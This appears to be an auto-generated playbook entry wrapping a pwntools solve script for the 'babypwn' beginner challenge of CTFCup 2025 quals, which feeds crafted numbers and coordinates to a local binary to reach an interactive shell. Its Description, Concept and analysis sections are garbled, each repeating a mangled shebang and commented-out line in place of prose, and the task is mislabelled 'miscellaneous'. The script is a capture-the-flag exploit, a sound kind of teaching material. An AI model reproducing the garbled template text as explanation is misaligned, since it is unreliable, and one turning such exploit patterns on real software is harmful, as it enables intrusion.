# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-84F83D914A355694`
> Repository: acisoru/ctfcup2025-quals
> Original path: tasks/beginners/babypwn/solve/exploit.py
> Source: https://github.com/acisoru/ctfcup2025-quals/blob/299f6cbd94b6f094eb4c8323d306c7478fdb799a/tasks/beginners/babypwn/solve/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Ctfcup 2025 Quals
**Difficulty:** 

## Description

!/usr/bin/env python3 # p = remote("localhost", 1337)

## Concept

!/usr/bin/env python3 # p = remote("localhost", 1337)

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 # p = remote("localhost", 1337)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *

if __name__ == "__main__":
    p = process("./babypwn")
    # p = remote("localhost", 1337)

    p.sendlineafter(b": ", b"254")
    p.recvuntil("Enter coordinates (row col): ")
    p.sendline("28 0")

    for _ in range(4):
        p.recvuntil("Enter coordinates (row col): ")
        p.sendline(f"1 {_}".encode())

    p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `acisoru/ctfcup2025-quals`
- Path: `tasks/beginners/babypwn/solve/exploit.py`
- Commit: `299f6cbd94b6f094eb4c8323d306c7478fdb799a`
- URL: https://github.com/acisoru/ctfcup2025-quals/blob/299f6cbd94b6f094eb4c8323d306c7478fdb799a/tasks/beginners/babypwn/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
